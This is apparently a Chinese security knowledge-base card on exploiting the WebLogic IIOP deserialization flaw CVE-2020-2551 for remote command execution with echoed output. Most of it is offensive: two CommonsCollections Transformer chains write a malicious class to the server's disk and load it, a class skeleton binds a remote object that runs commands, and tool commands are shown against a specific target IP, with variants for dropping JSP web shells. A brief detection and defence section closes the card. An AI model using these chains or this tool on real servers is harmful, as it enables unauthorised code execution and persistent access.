---
id: web-java-component-weblogic-iiop-fileoutputstream-local-class-rebind-echo
title: WebLogic IIOP 反序列化回显变体：FileOutputStream gadget 将 ClusterMasterRemote 实现类写入服务器本地磁盘，URLClassLoader 本地加载并反射调用绑定方法，lookup 后方法返回值带回命令输出
type: scenario
domain: web
path: web/java/component/weblogic
technique: weblogic-iiop-fileoutputstream-local-class-rebind-echo
tags:
- weblogic
- java
- deserialization
- iiop
- rmi
- jndi
- echo
- classloader
- file-write
- cve-2020-2551
cve:
- CVE-2020-2551
severity: critical
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1208
  verified_at: '2026-12-14T02:41:52+08:00'
  notes: 已对照原文全文与全部 7 张图片核对：RMI Hello 回显实验、ClusterMasterRemote 接口、FileOutputStream 写 class 落地、本地 URLClassLoader 加载并反射调用绑定方法、lookup 取回显，以及 weblogic-iiop 工具 addexec/execbind/result 流程均与原文及截图一致。CVE-2020-2551 为按协议推断且正文已注明，原文无版本区间故未填 affected_versions，正确。dedup 与既有 T3/IIOP rebind 回显卡属不同类加载变体（本地写 class vs 远程 jar/字节码内嵌），理由成立。
url: /docs/web/java/component/weblogic/web-java-component-weblogic-iiop-fileoutputstream-local-class-rebind-echo/
draft: false
kb_aliases:
- WebLogic IIOP 回显构造
- FileOutputStream 写 class 落地
- 本地 URLClassLoader 加载恶意类
- ClusterMasterRemote 绑定回显
- weblogic-iiop 工具 addexec/execbind/result
- InitialContext 绑定远程对象回显
---

## 一句话结论

WebLogic IIOP 反序列化（原文称"weblogic IIOP 漏洞"，按协议与时间对应 CVE-2020-2551）只有一次反序列化机会且默认无回显时，可把实现 `ClusterMasterRemote` 远程接口的恶意类先经改写后的 CommonsCollections Transformer 链用 `FileOutputStream.write` 写入服务器本地绝对路径，再用 `URLClassLoader` 从本地路径 `loadClass` 并反射调用其静态绑定方法（内部 `new InitialContext()` 把自身实例绑定进命名服务），随后攻击端 `lookup` 该绑定名得到远程对象代理，调用其命令执行方法，由 RMI/IIOP 返回值把命令输出带回。

## 原理

- **RMI/IIOP 方法调用天然是双向通道**：远程接口的方法在服务端执行，参数与返回值随协议往返。只要服务端存在一个攻击者可调用的远程对象，其"执行命令并返回输出"的方法就是现成的回显通道。原文先用一个 RMI 示例验证：`interface Hello extends Remote { String exec(String cmd) throws RemoteException; }`，实现类用 `Runtime.exec` 执行命令、`Scanner` 读取 stdout 作为返回值；服务端 `UnicastRemoteObject.exportObject` 导出后 `registry.bind("Hello", h)`，客户端 `lookup("Hello")` 后调用 `exec("whoami")` 直接打印结果，回显成立。
- **WebLogic 自带合适的远程接口**：7001 端口同时承载 T3、IIOP 等多种协议，不需要额外开端口；服务端 JVM 自带 `ClusterMasterRemote` 接口（`extends Remote`，`JNDI_NAME = "weblogic/cluster/singleton/ClusterMasterRemote"`，方法 `setServerLocation/getServerLocation` 均抛 `RemoteException`），完全满足 RMI 远程接口的导出条件，可直接作为恶意远程对象的接口。
- **为什么要自己"送类"进去**：反序列化只能投递对象状态，不能投递类代码；已有 PoC 里用 `Gadgets.createMemoitizedProxy(...)` + `initialContext.rebind` 的写法与 `UnicastRemoteObject.exportObject` 后的 `bind` 不同，代理对象不满足远程对象的导出/绑定要求，无法直接得到可调用的回显对象。因此必须把自定义实现类加载进目标 JVM。
- **落地式类加载（本卡独立点）**：改写 CommonsCollections 3.1 链，先用 `ConstantTransformer(FileOutputStream.class)` → `getConstructor(String)` → `newInstance(绝对路径)` → `write(classBytes)` 把编译好的恶意类字节写到服务器本地磁盘；再用第二条链 `ConstantTransformer(URLClassLoader.class)` → `getConstructor(URL[].class)` → `newInstance(new URL[]{new URL(本地路径)})` → `loadClass(className)` → `getMethod(绑定方法, String.class)` → `invoke(null, "")` 加载该类并反射执行其静态绑定方法。该路线不需要攻击端提供远程 jar（对比远程 `URLClassLoader` 加载 HTTP jar），也不依赖字节码内嵌 gadget（对比 `DefiningClassLoader`），代价是要求目标存在可写且路径已知的目录。
- **绑定与回显**：恶意类的绑定方法内部用 `Context ctx = new InitialContext();` 把自身实例 `bind/rebind` 到命名服务（如 `tttt`）；绑定完成后，攻击端 `InitialContext.lookup("tttt")` 取回 `ClusterMasterRemote` 代理，调用其命令执行方法（原文工具中的 exec 方法），服务端执行命令并把 stdout 作为返回值带回，与 RMI Hello 示例的回显方式一致。
- **为什么成立（本质）**：把"一次性反序列化执行"转化为"注册一个可反复调用的远程对象"——后续命令执行发生在正常 RMI/IIOP 方法调用中，不经过反序列化过滤器，也绕开了单次请求无回显的限制；IIOP 入口本身不经 T3 黑名单，是该路线能加载 CC 链的前提。

## 触发条件

- 目标存在 WebLogic IIOP 反序列化入口（原文称 IIOP 漏洞，7001 端口多协议可达）。
- 目标 classpath 存在可用的 CommonsCollections 3.1 gadget（原文称某些 WebLogic 版本自带）。
- 服务器本地存在攻击者已知的可写绝对路径，能落地 class 文件。
- 攻击端能访问目标的命名服务并 `lookup` 绑定对象（IIOP/RMI 可达；NAT 映射场景需修正 IOR 中的 host）。
- 目标 JVM 可加载 `ClusterMasterRemote` 接口（WebLogic 自带）。

## 利用步骤

1. 编写实现 `ClusterMasterRemote` 的恶意类：实现 `setServerLocation(String, String)` 与命令执行方法（原文结构为执行命令并返回输出）；另写一个**静态**绑定方法（形如 `public static void xxx(String s)`），内部 `new InitialContext()` 把恶意对象实例绑定到指定名字（原文示例名 `tttt`）。
2. 编译该类并读取 class 字节。
3. 构造第一条 CC 链（写文件）：`FileOutputStream.class` → `getConstructor(String)` → `newInstance(绝对路径)` → `write(classBytes)`，把 class 字节写入服务器本地磁盘。
4. 构造第二条 CC 链（本地加载 + 绑定）：`URLClassLoader.class` → `getConstructor(URL[].class)` → `newInstance(new URL[]{new URL(本地路径)})` → `loadClass(className)` → `getMethod(绑定方法, String.class)` → `invoke(null, "")`，执行静态绑定方法，把恶意远程对象注册进命名服务。
5. 攻击端 `InitialContext.lookup("tttt")` 得到 `ClusterMasterRemote` 代理，调用命令执行方法，读取返回值即命令输出。
6. 工具化流程（原文实测）：`weblogic-iiop-*.jar` 依次执行 `addexec`（写入/安装恶意类）、`execbind`（绑定实例）、`result`（交互输入命令取回显），目标为 192.168.23.149:7001（Windows），`ipconfig` 输出成功带回。

## PoC

写 class 落地的 Transformer 链（原文核心片段）：

```java
Transformer[] transformers = {
    new ConstantTransformer(FileOutputStream.class),
    new InvokerTransformer("getConstructor", new Class[]{Class[].class},
            new Object[]{new Class[]{String.class}}),
    new InvokerTransformer("newInstance", new Class[]{Object[].class},
            new Object[]{new Object[]{path}}),          // 服务器本地绝对路径
    new InvokerTransformer("write", new Class[]{byte[].class},
            new Object[]{classBytes})                   // 恶意类字节
};
```

本地 URLClassLoader 加载并反射调用绑定方法（原文核心片段）：

```java
Transformer[] transformers = {
    new ConstantTransformer(java.net.URLClassLoader.class),
    new InvokerTransformer("getConstructor", new Class[]{Class[].class},
            new Object[]{new Class[]{URL[].class}}),
    new InvokerTransformer("newInstance", new Class[]{Object[].class},
            new Object[]{new Object[]{new URL[]{new URL(classPath)}}}),  // 本地 class 路径
    new InvokerTransformer("loadClass", new Class[]{String.class},
            new Object[]{className}),
    new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class},
            new Object[]{method, new Class[]{String.class}}),            // 静态绑定方法
    new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class},
            new Object[]{null, new String[]{""}})
};
```

绑定完成后取回显（原文）：

```java
ClusterMasterRemote clusterMasterRemote =
        (ClusterMasterRemote) initialContext.lookup("tttt");
// 调用其命令执行方法，返回值即命令输出
```

恶意类骨架（据原文步骤重构，非原文代码；原文未贴出该类完整源码）：

```java
public class RemoteImpl implements ClusterMasterRemote {
    public void setServerLocation(String a, String b) {}
    public static void bindMe(String s) throws Exception {
        new InitialContext().rebind("tttt", new RemoteImpl());   // 绑定自身实例
    }
    public String getServerLocation(String cmd) {                 // 或 exec(String cmd)
        // ProcessBuilder/Runtime.exec 执行 cmd，读取 stdout 作为返回值
    }
}
```

工具化实测（原文截图）：

```text
java -jar weblogic-iiop-10-12.1.jar 192.168.23.149 7001 addexec windows
java -jar weblogic-iiop-10-12.1.jar 192.168.23.149 7001 execbind windows
java -jar weblogic-iiop-10-12.1.jar 192.168.23.149 7001 result
please input cmd:>ipconfig
...（目标 Windows 的 IP 配置输出被带回）
```

说明：原文手动链只给出两条 Transformer 链与步骤，恶意类完整源码与最终序列化字节未公开；端到端回显由上述工具在 Windows 目标上演示成功，故置信度 medium。

## 变体与关联

- **同场景不同类加载手法**：[[web-java-component-weblogic-t3-iiop-rebind-remoteimpl-getserverlocation-echo]] 用远程 jar（`URLClassLoader` HTTP）或字节码内嵌（`DefiningClassLoader`）加载恶意类后 rebind，`getServerLocation("showmecode"+cmd)` 回显；本卡是该场景的"写本地 class + 本地 URLClassLoader"落地变体，不需要攻击端提供 jar，但要求服务器可写路径。二者最终都归结为"绑定远程对象、lookup 调方法回显"。
- **工具级利用与入口**：[[web-java-component-weblogic-cve-2020-2551-iiop-echo-rce]]（WebLogicTool ECHO 模式）、[[web-java-component-weblogic-cve-2020-2551-iiop-bind-any-deserialization]]（IIOP `bind_any` 反序列化入口与手工 JNDI 远程类加载）。
- **可达性边界**：NAT/容器映射下 IIOP 返回内网 IOR 导致 lookup 失败时，见 [[web-java-component-weblogic-cve-2020-2551-iiop-nat-ior-host-bypass]]。
- **变体**：写文件链可改写到 webroot 落地 JSP/内存马；类加载原语可换 `TemplatesImpl`、BCEL、`RemoteConstructor`（CVE-2020-14644）；绑定名、类名、方法名可任意替换；绑定接口也可换其他 `extends Remote` 的 WebLogic 内置接口。
- **边界**：T3 路径受 `WeblogicObjectInputFilter` 黑名单约束，IIOP 入口无该黑名单但可能被关闭/限制；JEP290、补丁、目标目录只读或路径未知、CC 库缺失时失效。

## 检测与防御

- **检测**：IIOP/T3 流量中出现 Java 序列化魔数与 `FileOutputStream`、`URLClassLoader`、`ClusterMasterRemote` 等类名特征；服务器磁盘出现陌生 `.class` 文件（尤其临时目录、应用目录）；命名服务出现陌生绑定名（如 `tttt`）与陌生实现类；WebLogic 日志中的 IIOP 反序列化异常、`ClassNotFoundException`；异常子进程（cmd.exe/powershell）由 WebLogic 进程拉起。
- **防御**：安装 Oracle CPU 修复 IIOP 反序列化漏洞（CVE-2020-2551）；关闭或限制 IIOP/T3 端点到可信来源；启用 JEP290 反序列化过滤；WebLogic 以低权限账号运行并限制应用目录写权限；监控 JNDI 绑定与类文件落地；出网与子进程审计。
